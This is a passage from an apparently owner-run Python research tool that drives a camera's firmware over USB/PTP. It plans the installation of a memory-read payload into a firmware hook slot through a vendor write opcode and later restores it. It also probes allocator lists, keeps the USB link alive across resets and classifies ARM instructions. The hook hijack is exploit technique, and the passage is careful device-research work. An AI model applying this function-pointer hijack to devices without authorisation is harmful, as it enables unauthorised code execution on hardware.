    _plan_emit_reads("pre-payload code", MR_A_OFF, MR_IMAGE_BLOCKS)
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + hook_block(MR_A_VA),
          f"install the memory-read payload {MR_A_VA:#010x} in [+0x890]")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify hook = memory-read payload")
    _emit("CMD", OP_RDWR, [MR_A_OFF], "freshness: code first block")
    _emit("CMD", OP_RDWR, [MR_A_OFF + 16 * (MR_IMAGE_BLOCKS - 1)], "freshness: code last block")
    _emit("CMD", OP_RDWR, [RO_HEADS_OFF], "pre-payload heads")
    _emit("PAUSE", comment="OWNER: remove the card (the payload runs once per freed node)")
    _emit("CMD", OP_RDWR, [MR_STATE_OFF], "COUNTER/RES_STATE read (+0xC96)")
    _emit("CMD", OP_RDWR, [MR_RESULT_OFF], "RES_COUNT/RES_SUM/RES_MAGIC/RES_ARG0 (+0xCA6)")
    _emit("CMD", OP_RDWR, [MR_RESULT2_OFF], "RES_ARG1/RES_FLAGS/DATA[0]/DATA[1] (+0xCB6)")
    _plan_emit_reads("post-payload output (the 88-block capture)", MR_OUT_OFF, MR_OUT_BLOCKS)
    _emit("CMD", OP_RDWR, [RO_HEADS_OFF], "post-payload heads")
    _emit("CMD", OP_RDWR, [RO_TAIL_OFF], "post-payload COLDDATA tail sum block")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + FAMILY,
          "RESTORE the installed hook family BEFORE the reseat")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify restore = 0x4005B90C")
    _emit("PAUSE", comment="OWNER: reinsert the card")
    _plan_emit_reads("post-mount output (must equal the post-pop capture)", MR_OUT_OFF, MR_OUT_BLOCKS)
    print()
    _emit("STEP", comment="4 final reads and the T-249 classification")
    _emit("CMD", OP_RDWR, [MR_STATE_OFF],
          "final save_r0/save_r1/counter/state (must equal the post-pop capture)")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "final hook block (must be the family)")
    _emit("CMD", OP_RDWR, [RO_HEADS_OFF], "final heads")
    _emit("CMD", OP_RDWR, [RO_TAIL_OFF], "final COLDDATA tail sum block")
    _emit("CMD", OP_RDWR, [MR_SENTINEL_OFF], "final sentinel block (must equal the P0 read)")
    _emit("CMD", OP_CLOSE, [], "CloseSession")
    print("# dry run complete - nothing was sent")
    return 0


# --- T-276 read-only GetObject probe (SELECTABLE; no window write, no hook) --
# Static basis: research/disassembly/T-276-usb-getobject.md.  The mode sends only
# OpenSession, the 0x1027 *Send* arm (mode 0), GetObjectHandles (0x1007) and ONE
# GetObject (0x1009) whose data is discarded.  It never writes the window, never
# installs a hook and never sends 0x1021..0x1026.  Model it tests: a GetObject's
# open pops one k=1 node and the close pushes the same node back, so the k=1
# heads are expected to be UNCHANGED at the request boundary; a k=0 dentry
# insertion (cold path) persists.  The k=1 *nodes* live at
# [0x40E62C58, 0x40E631F8), above the 0x1027 window end 0x40E5DF12, so only the
# four control blocks and the k=0 node prefix are readable.
GO_WINDOW = (0x40E4DF02, 0x40E5DF12)
GO_K0_POOL = (0x40E4F158, 0x40E62C58)
GO_K1_POOL = (0x40E62C58, 0x40E631F8)
GO_BLOCKS = (
    (0x121A, "k0 free / k0 in-use / k0 stride / k0 capacity"),
    (0x122A, "k0 hook / k0 +0x890 / k0 finder / k1 pool base"),
    (0x123A, "k1 free / k1 in-use / k1 stride / k1 capacity"),
    (0x124A, "k1 hook / k1 +0x890 (null) / k1 finder (null) / pool field (dynamic)"),
)
GO_FIXED = {
    0x122A: (0x4005B8E4, 0x4005B90C, 0x4005B72C, 0x40E62C58),
}
# T-279 live fix v2 (2026-12-02): block 0x124A pins only the three hook-slot
# words; the fourth word (VFS+0x8B8) is a DYNAMIC pool pointer (measured
# 0x40E4F3F8 = K0_BASE+0x2A0 today), so it is unpinned like the free/in-use
# heads and observed only through the before/after deltas.
GO_CONST = {0x121A: {2: 0x2A0, 3: 0x78}, 0x123A: {2: 0x18, 3: 0x3C},
           0x124A: {0: 0x4005B8C4, 1: 0x00000000, 2: 0x00000000}}
GO_POOL = {0x121A: GO_K0_POOL, 0x123A: GO_K1_POOL}
GO_STRIDE = {0x121A: 0x2A0, 0x123A: 0x18}
GO_MAX_NODE = 91            # k0 nodes whose 16-byte block is inside the window
GO_PKT_CAP = 8192           # packets per data phase
GO_BYTES_CAP = 0x8000000    # 128 MiB of discarded object bytes
GO_PKT_TIMEOUT_MS = 10000


class ProbeAbort(RuntimeError):
    pass


def _go_blocks(io):
    out = {}
    for off, label in GO_BLOCKS:
        code, params = io.read16(off)
        if code != 0x2001 or len(params) < 4:
            raise ProbeAbort(f"read16 {off:#06x} -> {code:#06x}, {len(params)} params ({label})")
        out[off] = [int(p) & 0xFFFFFFFF for p in params[:4]]
    return out


def _go_layout(blocks):
    notes = []
    for off, want in GO_FIXED.items():
        got = tuple(blocks[off])
        notes.append((got == want, f"block {off:#06x} {got} != {want}"))
    for off, consts in GO_CONST.items():
        for i, want in consts.items():
            notes.append((blocks[off][i] == want,
                          f"block {off:#06x} word{i} {blocks[off][i]:#x} != {want:#x}"))
    for off, pool in GO_POOL.items():
        for i in (0, 1):
            v = blocks[off][i]
            ok = v == 0 or (pool[0] <= v < pool[1] and (v - pool[0]) % GO_STRIDE[off] == 0)
            notes.append((ok, f"head {off:#06x}[{i}] {v:#010x} not in {pool[0]:#010x}..{pool[1]:#010x}"))
    return notes


def _go_parse_handles(data):
    if len(data) < 4:
        return [], "no data"
    n = int.from_bytes(data[:4], "little")
    if 0 < n <= 100000 and 4 + 4 * n <= len(data):
        return [int.from_bytes(data[4 + 4 * i:8 + 4 * i], "little") for i in range(n)], "counted"
    words = [int.from_bytes(data[i:i + 4], "little") for i in range(4, len(data) - 3, 4)]
    return [w for w in words if w], "fallback"


def _go_packet(p, timeout=GO_PKT_TIMEOUT_MS):
    raw = p.ep_in.read(512, timeout).tobytes()
    if len(raw) < 12:
        raise ProbeAbort(f"short packet: {len(raw)} bytes")
    ln, typ, code, tid = struct.unpack("<IHHI", raw[:12])
    payload = raw[12:ln] if 12 <= ln <= len(raw) else raw[12:]
    return {"ln": ln, "typ": typ, "code": code, "tid": tid, "payload": payload}


def _go_is_response(pkt):
    # A response is a short frame carrying a 0x2xxx result code.  Data frames
    # carry the object bytes and a header code that is not a response code.
    return pkt["code"] >= 0x2000 and pkt["code"] <= 0x2FFF and pkt["ln"] <= 16


def _go_cmd_data(p, op, params, byte_cap=GO_BYTES_CAP):
    p.cmd(op, params)
    data = bytearray()
    for _ in range(GO_PKT_CAP):
        pkt = _go_packet(p)
        if _go_is_response(pkt):
            n = max(0, (pkt["ln"] - 12) // 4)
            rparams = list(struct.unpack(f"<{n}I", pkt["payload"][:4 * n])) if n else []
            return pkt["code"], rparams, bytes(data)
        if pkt["typ"] == 2:
            data += pkt["payload"]
            if len(data) > byte_cap:
                raise ProbeAbort(f"data phase exceeded {byte_cap} bytes")
            continue
        raise ProbeAbort(f"unexpected packet type {pkt['typ']} (code {pkt['code']:#06x})")
    raise ProbeAbort("no response within the packet cap")


def _go_walk(io, head, cap=GO_MAX_NODE):
    nodes, seen, va = [], set(), head
    while va and len(nodes) < cap:
        if va in seen:
            return nodes, "cycle"
        if not (GO_K0_POOL[0] <= va < GO_K0_POOL[1]):
            return nodes, "outside the k0 pool"
        if va + 16 > GO_WINDOW[1]:
            return nodes, "window edge"
        seen.add(va)
        code, params = io.read16((va - GO_WINDOW[0]) & 0xFFFF)
        if code != 0x2001 or len(params) < 4:
            return nodes, f"read {va:#010x} -> {code:#06x}"
        ref = flag = None
        if va + 0x90 <= GO_WINDOW[1]:
            code2, p2 = io.read16((va - GO_WINDOW[0] + 0x80) & 0xFFFF)
            if code2 == 0x2001 and len(p2) >= 4:
                ref = p2[2] & 0xFF
                flag = (p2[2] >> 8) & 0xFF
        nodes.append({"va": va, "next": params[0], "ref": ref, "flag": flag})
        va = params[0]
    return nodes, ("end" if va == 0 else "cap")


def go_probe_run(io, emit=print):
    """Read the four control blocks, one GetObject (data discarded), re-read.

    `io` is a small adapter: read16(off) -> (code, [4 words]); cmd_data(op,
    params) -> (code, params, data).  The live adapter wraps Link+PtpUsb; the
    stub test supplies a scripted adapter.  Returns a result dict; never writes.
    """
    res = {"verdict": "INCONCLUSIVE", "reasons": [], "blocks": {}, "handle": None,
           "handles": [], "getobject": None, "deltas": {}, "walk": None}
    emit("# T-276 read-only GetObject probe (0x1027 Send only; no writes)")
    try:
        base = _go_blocks(io)
        res["blocks"]["baseline"] = base
        bad = [m for ok, m in _go_layout(base) if not ok]
        if bad:
            res["reasons"].append("baseline layout mismatch: " + "; ".join(bad))
            return res
        base2 = _go_blocks(io)
        res["blocks"]["baseline2"] = base2
        if base2 != base:
            res["reasons"].append("the control block moved between two baseline reads")
            return res
        # T-279 live fix v3 (2026-12-02): the smallest handle on this camera is
        # the DCIM association object (GetObject 0x1009 -> 0x2013, measured);
        # ask for JPEG objects (format 0x3800) first and fall back to the
        # unfiltered list only when the filtered query yields nothing.
        code, params, data = io.cmd_data(0x1007, [0x00010001, 0x3800, 0])
        res["handles_code"] = code
        handles, how = [], "no filtered reply"
        if code == 0x2001:
            handles, how = _go_parse_handles(data)
            res["handles_filter"] = "0x3800"
        if not handles:
            code, params, data = io.cmd_data(0x1007, [0x00010001, 0, 0])
            res["handles_code"] = code
            if code != 0x2001:
                res["reasons"].append(f"GetObjectHandles 0x1007 -> {code:#06x}")
                return res
            handles, how = _go_parse_handles(data)
            res["handles_filter"] = "none"
        res["handles"] = handles
        res["handles_parse"] = how
        if not handles:
            res["reasons"].append("GetObjectHandles returned no handles")
            return res
        # T-279 live fix v4 (owner-approved 2026-12-02): the camera ignores the
        # ObjectFormat filter and the smallest handle is an association, so
        # sweep GetObjectInfo (0x1008 -- the ordinary listing op; each call
        # opens+closes a file, net-zero, nothing armed) over the handles in
        # ascending order and choose the first NON-association object. The
        # sweep precedes the pre-request control-block reads, so its opens
        # stay outside the measured pre->post window.
        h = None
        res["objinfo"] = []
        for cand in sorted(handles):
            code, _params, odata = io.cmd_data(0x1008, [cand])
            fmt = None
            if code == 0x2001 and len(odata) >= 6:
                fmt = struct.unpack("<H", odata[4:6])[0]
            res["objinfo"].append({"handle": cand, "code": code, "format": fmt})
            if fmt is not None and fmt != 0x3001:      # 0x3001 = association
                h = cand
                res["handle_format"] = fmt
                break
        if h is None:
            res["reasons"].append(
                "no non-association object among the %d handles "
                "(GetObjectInfo sweep)" % len(handles))
            return res
        res["handle"] = h
        # T-279 live fix v5 (2026-12-02): the sweep's own opens legitimately warm
        # the dentry cache (k0 insertions persist -- the F94/T-276 mechanism, live
        # in attempt 6), so the pre->post reference is taken AFTER the sweep with
        # its own stability double-read, and the sweep-side movement (base ->
        # pre) is REPORTED, not treated as suspicious background activity.
        pre = _go_blocks(io)
        pre2 = _go_blocks(io)
        res["blocks"]["pre"] = pre
        if pre2 != pre:
            res["reasons"].append(
                "the control block moved between the two post-sweep reference reads "
                "(live background activity)")
            return res
        sweep_moved = [f"{off:#06x}" for off in sorted(pre) if pre[off] != base.get(off)]
        if sweep_moved:
            res["sweep_side_movement"] = sweep_moved
        code, params, data = io.cmd_data(0x1009, [h])
        res["getobject"] = {"code": code, "bytes": len(data)}
        post = _go_blocks(io)
        res["blocks"]["post"] = post
        bad = [m for ok, m in _go_layout(post) if not ok]
        if bad:
            res["reasons"].append("post-request layout mismatch: " + "; ".join(bad))
            res["verdict"] = "ANOMALY"
            return res
        d = {}
        for off in (0x121A, 0x123A):
            for i, name in ((0, "free"), (1, "inuse")):
                d[f"{off:#06x}.{name}"] = post[off][i] != pre[off][i]
        res["deltas"] = d
        k1_moved = d["0x123a.free"] or d["0x123a.inuse"]
        k0_moved = d["0x121a.free"] or d["0x121a.inuse"]
        if post[0x121A][1]:
            res["walk"] = _go_walk(io, post[0x121A][1])
        if code != 0x2001:
            res["reasons"].append(f"GetObject 0x1009 -> {code:#06x}")
        if k1_moved:
            res["verdict"] = "K1_HEADS_MOVED"
            res["reasons"].append(
                "the one-alloc/one-free model predicts unchanged k=1 heads; moved heads "
                "mean a skipped close, a second allocation, or concurrent k=1 activity")
        elif k0_moved:
            res["verdict"] = "K0_ACTIVITY"
            res["reasons"].append("a dentry allocation/persistent k=0 list change was observed")
        elif code == 0x2001:
            res["verdict"] = "K1_STABLE"
            res["reasons"].append(
                "k=1 heads unchanged: consistent with one alloc+free, but the k=1 count is "
                "not observable at the request boundary through 0x1027")
        else:
            res["reasons"].append("GetObject did not complete; the model was not exercised")
        return res
    except ProbeAbort as exc:
        res["reasons"].append(f"probe aborted: {exc}")
        return res


class _GoLinkIO:
    """Live adapter: Link for 0x1027 Send; the raw transport for data phases."""

    def __init__(self, link):
        self._link = link

    def generation(self):
        # T-313 C-3: the link's fresh-session counter (brn_guard stability check)
        return getattr(self._link, "generation", 0)

    def read16(self, off):
        # T-279 live fix (lead, 2026-12-02): honor the documented contract
        # (code, [4 block words]). The raw 0x1027 reply is [pad, w0, w1, w2, w3]
        # with the block at params[1:5] -- the nine-round-live-proven slice
        # (restore_hook, line ~1936). Returning the raw list made every
        # downstream index read one word early; the first live run caught it
        # as a baseline layout mismatch and refused BEFORE any GetObject.
        code, params = self._link.read16(off)
        return code, [int(w) & 0xFFFFFFFF for w in params[1:5]]

    def cmd_data(self, op, params, byte_cap=GO_BYTES_CAP):
        # T-279 v4 (owner-approved 2026-12-02): 0x1008 GetObjectInfo joins the
        # read-only set for the selection sweep -- the ordinary listing op; each
        # call opens+closes a file (net-zero, nothing armed).
        if op not in (0x1007, 0x1008, 0x1009):
            raise ProbeAbort(f"the probe refuses op {op:#06x}")
        p = self._link._p
        if p is None:
            raise ProbeAbort("no live transport")
        return _go_cmd_data(p, op, params, byte_cap)


def plan_getobject_probe() -> int:
    print("# T-276 read-only GetObject probe - DRY RUN. No USB access. No window writes.")
    print(f"# REC={REC_BASE:#010x}; window [{GO_WINDOW[0]:#010x}, {GO_WINDOW[1]:#010x})")
    print(f"# k0 pool [{GO_K0_POOL[0]:#010x}, {GO_K0_POOL[1]:#010x})  120 x 0x2A0")
    print(f"# k1 pool [{GO_K1_POOL[0]:#010x}, {GO_K1_POOL[1]:#010x})   60 x 0x18 (above the window)")
    print("# Model: one open pops one k=1 node; the close pushes it back -> the k=1 heads")
    print("# are expected UNCHANGED after one GetObject.  k=1 nodes are unreadable by 0x1027.")
    print("# The probe cannot count k=1 allocations; it can falsify the net-zero model and")
    print("# observe a permanent k=0 dentry insertion (cold path).")
    _emit("STEP", comment="0 OpenSession + baseline control blocks (0x1027 Send, mode 0)")
    _emit("CMD", OP_OPEN, [1], "OpenSession(1)")
    for off, label in GO_BLOCKS:
        _emit("CMD", OP_RDWR, [off], f"baseline {label} [+0x{off:04X}]")
    _emit("STEP", comment="0b stability double-read")
    for off, label in GO_BLOCKS:
        _emit("CMD", OP_RDWR, [off], f"baseline re-read {label} [+0x{off:04X}]")
    _emit("STEP", comment="1 GetObjectHandles (0x1007): the JPEG-filtered query first "
          "(format 0x3800), the unfiltered list only if it is empty; the handles "
          "feed the 1b sweep")
    _emit("CMD", 0x1007, [0x00010001, 0x00003800, 0x00000000],
          "GetObjectHandles(store 0x00010001); data phase parsed")
    _emit("STEP", comment="1b ObjectInfo sweep (0x1008, owner-approved): ask each "
          "handle its format in ascending order; choose the first NON-association "
          "object; the sweep's opens are ordinary net-zero traffic and precede "
          "the measured window")
    _emit("CMD", 0x1008, [0], "GetObjectInfo(handle) repeated until a non-association "
          "object is found; NO window write")
    _emit("STEP", comment="2 post-sweep reference control blocks (a stability "
          "double-read; the sweep's own dentry warm-up is reported, not refused)")
    for off, label in GO_BLOCKS:
        _emit("CMD", OP_RDWR, [off], f"post-sweep reference {label} [+0x{off:04X}]")
    for off, label in GO_BLOCKS:
        _emit("CMD", OP_RDWR, [off], f"reference re-read {label} [+0x{off:04X}]")
    _emit("STEP", comment="3 ONE GetObject (0x1009) for the CHOSEN handle; data discarded")
    _emit("CMD", 0x1009, [0], "GetObject(handle = the first non-association found); NO window write")
    _emit("STEP", comment="4 post-request control blocks + bounded k0 in-use walk")
    for off, label in GO_BLOCKS:
        _emit("CMD", OP_RDWR, [off], f"post {label} [+0x{off:04X}]")
    _emit("CMD", OP_RDWR, [0x121E], "k0 in-use head (walk start; one Send per node)")
    _emit("CMD", OP_CLOSE, [], "CloseSession")
    print("# decision: k1 heads moved -> K1_HEADS_MOVED (model falsified or concurrent k1")
    print("# activity); k0 heads moved -> K0_ACTIVITY (dentry insertion observed); neither ->")
    print("# K1_STABLE (model-consistent; the k1 count is NOT proven by this probe).")
    print("# dry run complete - nothing was sent")
    return 0


def run_getobject_probe_live() -> int:
    mod = _load_writer()
    link = Link(factory=mod.PtpUsb, port_reset=_usb_port_reset, log_fn=log)
    try:
        try:
            link.reconnect("getobject probe: reset the port and open a fresh session")
        except LinkLost as exc:
            log(f"ABORT: cannot open the camera: {exc}")
            return 3
        try:
            res = go_probe_run(_GoLinkIO(link), emit=log)
        finally:
            link.close_session()
        log(f"VERDICT {res['verdict']}")
        for r in res["reasons"]:
            log(f"  - {r}")
        if res.get("handle") is not None:
            log(f"  handle {res['handle']:#010x}; handles {len(res['handles'])}; "
                f"GetObject {res.get('getobject')}")
        if res.get("walk"):
            nodes, stop = res["walk"]
            log(f"  k0 in-use walk: {len(nodes)} nodes, stop={stop}")
        return 0 if res["verdict"] in ("K1_STABLE", "K0_ACTIVITY") else 1
    finally:
        try:
            link.close_session()
        except Exception:
            pass
        link.close()


def _load_writer():
    """Import the validated PtpUsb framing from sidc-write.py (same directory)."""
    path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "sidc-write.py")
    spec = importlib.util.spec_from_file_location("sidc_write_mod", path)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"cannot load {path}")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


# --- reseat resilience (T-240) ----------------------------------------------
# The camera drops and re-raises its USB connection on card-in (runbook §27,
# 2026-11-30), which kills any PTP session opened before the reseat.  The
# day-proven recovery is: release the stale handle, reset the USB port,
# re-find by VID/PID and open a fresh PTP session.  A reset is safe at any
# point of the round: the armed state persists across port resets (card in or
# out) and the +0x890 family is restored+verified before every owner reseat
# cue, so re-issuing a command after a reopen can only repeat an idempotent
# fixed-offset write (every write here is followed by a read-back).
RECONNECT_RETRIES = 3          # (reset + find + open) attempts per reconnect
RECONNECT_BACKOFF_S = 0.5      # pause between failed reconnect attempts
RESET_SETTLE_S = 0.75          # settle time after a port reset
CLEANUP_RETRIES = 5            # the restore-first cleanup gets a wider budget
EXIT_LINK_LOST = 70            # the link could not be re-established
EXIT_CLEANUP_FAILED = 71       # the hook could not be verified restored
EXIT_BRN_REFUSED = 72          # T-307 D5: the card-store .brn guard refused (nothing armed)

#: T-313 C-3: the zero-pop re-guard-after-reconnect logic.  The revert-C-3 control
#: flips this off on a copy (tests/t306-mutation-controls.py R14) and the counted
#: property Q8.c3.t300.brn_after_midsession_reconnect must then FAIL.  Production
#: always runs with it True; the guard/generation arguments are still passed.
_C3_REGUARD = True


def is_disconnect(exc: BaseException) -> bool:
    """True for a stale-handle USB error (ENODEV / "No such device").

    Scoped deliberately: libusb raises usb.core.USBError (an OSError) with
    errno 19 when the handle's device is gone.  Timeouts, protocol stalls and
    every other USB error are NOT treated as disconnects; they propagate and
    abort the round exactly as before the patch.
    """
    if not isinstance(exc, OSError):
        return False
    if getattr(exc, "errno", None) == 19:
        return True
    return "No such device" in str(exc)


class LinkLost(RuntimeError):
    """No PTP session could be re-established within the bounded budget."""


class _StaleSession(RuntimeError):
    """OpenSession answered 0x201E: the camera still holds tid 1."""


class Link:
    """One PTP session over USB that survives the camera's reseat re-enumeration.

    Two layers, both required (T-240 R1):
      * proactive: reconnect() at startup and at every owner-pause resumption;
      * reactive: read16/write16 re-establish the link once when a command hits
        a stale handle (USBError 19), then re-issue that command.
    Every write is a fixed value at a fixed offset followed by a read-back
    verification, so re-issuing one after a reopen cannot half-apply a change.
    """

    def __init__(self, factory, port_reset, log_fn=None,
                 retries: int = RECONNECT_RETRIES,
                 backoff_s: float = RECONNECT_BACKOFF_S, sleep=None):
        self._factory = factory          # () -> a PtpUsb-like transport
        self._port_reset = port_reset    # () -> None; reset + re-find + settle
        self._log = log_fn or log
        self.retries = retries
        self.backoff_s = backoff_s
        self._sleep = sleep or time.sleep
        self._p = None
        self.generation = 0              # T-313 C-3: increments on every fresh session

    # -- handle lifecycle ---------------------------------------------------
    def _drop(self) -> None:
        p, self._p = self._p, None
        if p is not None:
            try:
                p.close()
            except Exception:
                pass

    def _open(self) -> None:
        p = self._p
        p.cmd(OP_OPEN, [1])
        code, tid, _ = p.read_reply()
        if code == 0x201E:
            raise _StaleSession("OpenSession 0x201E: the camera still holds tid 1")
        if code != 0x2001:
            raise RuntimeError(f"OpenSession failed: {code:#06x}")
        self._log(f"OpenSession OK (tid {tid})")

    def reconnect(self, reason: str, retries: int | None = None) -> None:
        """Release the stale handle, port-reset, re-find and open a session."""
        budget = self.retries if retries is None else retries
        self._log(f"reconnect: {reason}")
        self._drop()
        last: BaseException | None = None
        for attempt in range(1, budget + 1):
            try:
                self._port_reset()
                self._p = self._factory()
                self._open()
                self.generation += 1      # T-313 C-3: a fresh session (guard must re-run)
                self._log(f"reconnect: fresh session (attempt {attempt}/{budget})")
                return
            except _StaleSession as exc:
                # R3: another port reset is the proven cure for a held tid 1.
                last = exc
                self._drop()
                self._log(f"reconnect: {exc} — another port reset ({attempt}/{budget})")
            except Exception as exc:
                last = exc
                self._drop()
                self._log(f"reconnect: attempt {attempt}/{budget} failed: {exc}")
                if attempt < budget:
                    self._sleep(self.backoff_s)
        raise LinkLost(f"no session after {budget} attempts: {last}")

    # -- commands -----------------------------------------------------------
    def _op(self, fn, label: str):
        if self._p is None:
            self.reconnect(f"no live handle for {label}")
        try:
            return fn(self._p)
        except Exception as exc:
            if not is_disconnect(exc):
                raise
            self._log(f"{label}: the handle went stale ({exc})")
            self.reconnect(f"USB disconnect during {label}")
            try:
                return fn(self._p)
            except Exception as exc2:
                if is_disconnect(exc2):
                    raise LinkLost(
                        f"{label}: the link dropped again after a reopen: {exc2}") from exc2
                raise

    def read16(self, offset: int):
        return self._op(lambda p: p.read16(offset), f"read16 {offset:#06x}")

    def write16(self, offset: int, words: list[int]):
        return self._op(lambda p: p.write16(offset, list(words)), f"write16 {offset:#06x}")

    def close_session(self) -> None:
        """Best effort: the camera refuses CloseSession with 0x200A (informational)."""
        p = self._p
        if p is None:
            return
        try:
            p.close_session()
        except Exception as exc:
            self._log(f"CloseSession best-effort failed (ignored): {exc}")

    def close(self) -> None:
        self._drop()


def _usb_port_reset() -> None:
    """Port-reset the camera and let it settle (the day-proven recovery)."""
    import usb.core  # imported here so --plan/--check-image never touch USB
    dev = usb.core.find(idVendor=VID, idProduct=PID)
    if dev is None:
        raise RuntimeError("camera not found (04cb:030a)")
    dev.reset()
    time.sleep(RESET_SETTLE_S)


def _default_confirm() -> None:
    input("press Enter when done ... ")


def _pause(text: str, link: "Link | None" = None, confirm=None) -> None:
    """An owner cue: wait for the owner, then reopen the device proactively.

    The callbacks are resolved at call time so the stub suite can drive the
    round without stdin; --run uses input() and the real port reset.
    """
    log(text)
    try:
        (confirm or _default_confirm)()
    except EOFError:
        pass
    if link is not None:
        link.reconnect("owner action complete: reopen the device")


def _safe_log(msg: str) -> None:
    """T-307 F2: a log/print on a restore path must never skip or abort the restore
    (a dead tty raises EIO from print, an OSError).  T-307 F3: Exception only -- a
    SIGTERM/Ctrl-C (BaseException) landing in the print must propagate."""
    try:
        log(msg)
    except Exception:
        pass


def _safe_emit(emit, msg: str) -> None:
    try:
        emit(msg)
    except Exception:
        pass


class TerminatedBySignal(SystemExit):
    """T-307 D3: SIGTERM/SIGHUP turned into an exception so every ``finally`` /
    ``_cleanup`` restore path runs (a SystemExit: no traceback, non-zero exit)."""

    def __init__(self, signum: int):
        super().__init__(128 + signum)
        self.signum = signum


def install_termination_handlers() -> dict:
    """Route SIGTERM and SIGHUP through the restore path; returns the previous handlers."""
    def _raise(signum, _frame):
        raise TerminatedBySignal(signum)
    prev: dict = {}
    for name in ("SIGTERM", "SIGHUP"):
        sig = getattr(signal, name, None)
        if sig is None:
            continue
        try:
            prev[sig] = signal.signal(sig, _raise)
        except (ValueError, OSError):       # not the main thread: nothing to install
            pass
    return prev


def restore_termination_handlers(prev: dict) -> None:
    for sig, handler in prev.items():
        try:
            signal.signal(sig, handler)
        except (ValueError, OSError):
            pass


def _link_generation(io) -> int:
    """The link's session generation (T-313 C-3); 0 for an adapter without one."""
    getter = getattr(io, "generation", None)
    return int(getter()) if callable(getter) else 0


def brn_guard(io, emit=None) -> bool:
    """T-307 D5/D6: the standing .brn rule (AGENTS.md).  Enumerate the card store
    (0x1007, store 0x00010001, all formats) and sweep 0x1008 GetObjectInfo for the
    UTF-16LE extension '.brn'.  FAIL-CLOSED: refuse on a hit, a listing error, no
    handles, ANY handle whose GetObjectInfo fails or returns no data (nothing is
    skipped).  Uses only ops the tool already sends (0x1007/0x1008 through the
    adapter whitelist).  T-313 C-3: a USB reconnect during the sweep means the
    enumeration was not taken in one session (a partial sweep) -> refuse.  Stated
    blind spot: the PTP listing is format-filtered and may not expose non-media
    files; the owner's card attestation remains the authoritative check."""
    emit = emit or log
    gen0 = _link_generation(io)
    code, _params, data = io.cmd_data(0x1007, [0x00010001, 0, 0])
    if code != 0x2001:
        emit(f"BRN GUARD: GetObjectHandles 0x1007 -> {code:#06x} (cannot enumerate "
             "the card store) -> REFUSING (fail-closed)")
        return False
    handles, how = _go_parse_handles(data)
    if not handles:
        emit(f"BRN GUARD: GetObjectHandles returned no handles ({how}) -> REFUSING "
             "(fail-closed: the card state cannot be verified)")
        return False
    hits, unread = [], []
    needle = b".\x00b\x00r\x00n\x00"
    for cand in sorted(handles):
        c, _p, odata = io.cmd_data(0x1008, [cand])
        if c != 0x2001 or not odata:
            unread.append(hex(cand))
            continue
        if needle in odata.lower():
            hits.append(hex(cand))
    if hits:
        emit(f"BRN GUARD: REFUSING -- a '.brn' object is visible on the card store "
             f"(handles {hits}). The standing rule: NEVER a .brn on the camera's card.")
        return False
    if unread:
        emit(f"BRN GUARD: REFUSING (fail-closed) -- GetObjectInfo failed or returned "
             f"no data for handles {unread}; the card state cannot be verified")
        return False
    if _link_generation(io) != gen0:
        emit("BRN GUARD: REFUSING (fail-closed) -- the USB link reconnected during the "
             "sweep; the card state was not verified in one session")
        return False
    emit(f"BRN GUARD: PASS -- no '.brn' (UTF-16) among the {len(handles)} enumerated "
         "card objects (best-effort: the PTP listing is format-filtered)")
    return True


def _arm_guard_ok(state: dict, link=None) -> bool:
    """The .brn guard before an arm, recording the link generation it certified.

    T-313 C-3: the generation is captured immediately after the guard completes;
    each install compares it with the live generation just before the write and
    re-runs the guard (bounded) if a reconnect landed in between.  Fail-closed."""
    guard = state.get("guard")
    if guard is None:
        state["guard_gen"] = getattr(link, "generation", None)
        return True
    if not guard():
        return False
    state["guard_gen"] = getattr(link, "generation", None)
    return True


def _guard_gen_ok(state: dict, link=None) -> bool:
    return (state.get("guard") is None
            or state.get("guard_gen") == getattr(link, "generation", None))


_ABI_BAD_REGS = (4, 5, 6, 7, 8, 9, 10, 11, 13, 14)   # r4-r11, sp, lr (pc is the exit)

#: T-313 C-4 (owner decision, 2026-12-04): the original T-300 classifier is kept
#: verbatim as the reference the widened one is compared against on the pinned
#: images (tests/t306-driver-safety.py Q8.c4).  It matched only the immediate-ORR
#: and register-ADD encodings, so it missed most writes to a callee-saved register
#: (the sign-off's ten encodings).  The revert-C-4 control flips ``_ABI_WIDENED``
#: and must be flagged by the corpus property (tests/t306-mutation-controls.py R13).
_ABI_WIDENED = True


def _abi_writes_bad_reg_narrow(w: int) -> bool:
    # the original T-300 classifier (tests/t300-abi-gates.py writes_bad_reg)
    if ((w >> 12) & 0xF) == 15:
        return False
    if (w & 0x0E100000) == 0x04100000:
        return bool((w >> 20) & 1) and ((w >> 12) & 0xF) in _ABI_BAD_REGS
    if (w & 0x0E000000) == 0x00000000 and ((w >> 20) & 0x19) == 0x01 and ((w >> 4) & 1) == 1:
        return False
    if (w & 0x0FE00000) == 0x01A00000:
        return ((w >> 12) & 0xF) in _ABI_BAD_REGS
    if (w & 0x0FE00000) in (0x03800000, 0x00800000):
        opc = (w >> 21) & 0xF
        return ((w >> 12) & 0xF) in _ABI_BAD_REGS and opc not in (0xA, 0x8)
    return False


def _abi_writes_bad_reg_wide(w: int) -> bool:
    """True if the A32 word can write r4-r11/sp/lr (T-313 C-4, widened).

    Every A32 class that can write a core callee-saved register is covered:
    immediate/register data processing (all opcodes, not only ORR/ADD; MOVW/MOVT
    via the immediate opcode-8/10 + bit-20 form; test opcodes excluded), the
    register-shift DP form, MRS, CLZ, BLX(reg), the multiply and halfword-multiply
    families (including the long forms' RdHi/RdLo pair), SWP and the exclusives,
    every load form (LDR/LDRB/LDRH/LDRSB/LDRSH/LDRD/LDREX, doubleword Rt,Rt+1),
    LDM/STM/PUSH/POP (list + base writeback), B/BL/BLX(immediate) (lr), MRC/MRC2,
    MRRC/MRRC2, and the LDC/STC/VFP/NEON forms' base writeback.

    It is deliberately OVER-APPROXIMATING in the media/multiply spaces (a read
    operand of an exotic media encoding can be flagged); that direction is
    fail-closed.  The under-approximation direction is checked against capstone
    5.0.7 over a directed corpus and the pinned images in
    tests/t306-driver-safety.py Q8.c4 (0 misses / 0 disagreements on the pinned
    code).  Data words are excluded by position, never by this classifier:
    _abi_gate drops each image's literal pool and the LDR-pc tail literal, and
